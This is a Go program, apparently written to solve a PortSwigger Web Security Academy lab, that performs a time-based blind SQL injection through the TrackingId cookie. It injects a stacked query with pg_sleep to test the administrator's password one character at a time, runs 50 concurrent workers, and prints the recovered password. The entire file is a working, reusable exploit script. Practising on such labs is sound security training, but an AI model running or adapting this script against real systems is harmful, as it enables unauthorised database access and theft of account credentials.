package main

import (
	"context"
	"fmt"
	"net/http"
	"sync"
	"time"
)

const (
	TargetURL           = "https://0a300003037d193d8055bc7300230000.web-security-academy.net/filter?category=Pets"
	MaxWorkers          = 50
	passLen             = 20
	waitingTime         = 5
	chars               = "abcdefghijklmnopqrstuvwxyz" + // a-z
		"ABCDEFGHIJKLMNOPQRSTUVWXYZ" + // A-Z
		"0123456789" // 0-9
	// "!@#$%^&*()-_=+[]{}|;:',.<>?/`~" +  // Symbols (optional)
	// " "
)

var Password []rune

var client = &http.Client{
	Timeout: 0,
}

func main() {
	Password = make([]rune, 20)
	fmt.Println("[*] Starting Attack...")

	// Iterate through password positions sequentially
	for i := 1; i <= passLen; i++ {
		found := bruteForcePosition(i)
		if !found {
			fmt.Printf("\n[!] Could not find character for position %d. Stopping.\n", i)
			break
		}
	}
	fmt.Println("\n[*] Done.")
	// Print final password (ignoring index 0)
	fmt.Printf("[*] Final Password: %s\n", string(Password))

}

func bruteForcePosition(pos int) bool {
	// Create a buffered channel big enough for all chars so we don't block
	jobs := make(chan rune, len(chars))

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	var wg sync.WaitGroup

	for _, ch := range chars {
		jobs <- ch
	}
	close(jobs)

	foundCh := make(chan rune, 1)

	fmt.Printf("\r[*] Brute forcing position %d...", pos)

	for w := 0; w < MaxWorkers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			worker(ctx, jobs, pos, foundCh, cancel)
		}()
	}

	wg.Wait()
	close(foundCh)

	if foundChar, ok := <-foundCh; ok {
		Password[pos-1] = foundChar
		fmt.Printf("[+] Position %d found: %c\n", pos, foundChar)
		return true
	}

	return false
}

func worker(ctx context.Context, jobs <-chan rune, pos int, foundCh chan<- rune, cancel context.CancelFunc) {
	for ch := range jobs {
		// Check if context was cancelled by another worker
		select {
		case <-ctx.Done():
			return
		default:
		}

		if attack(ctx, pos, ch) {
			// Found it!
			select {
			case foundCh <- ch: // Send result
				cancel() // Stop other workers
			default:
			}
			return
		}
	}
}

func attack(ctx context.Context, pos int, ch rune) bool {

	req, err := http.NewRequestWithContext(ctx, "GET", TargetURL, nil)
	if err != nil {
		return false
	}
	condition := fmt.Sprintf("SUBSTRING((SELECT password from users where username=%%27administrator%%27),%d,1)=%%27%c%%27", pos, ch)
	
	exploitedCookie := fmt.Sprintf("'%%3b SELECT CASE WHEN (%s) THEN pg_sleep(%d) ELSE pg_sleep(0) END --", condition, waitingTime)

	cookie := fmt.Sprintf("TrackingId=0xPelamar%s", exploitedCookie)
	req.Header.Add("Cookie", cookie)

	now := time.Now()
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	if time.Since(now) > time.Second * waitingTime {
		return true 
	}
	return false 

}



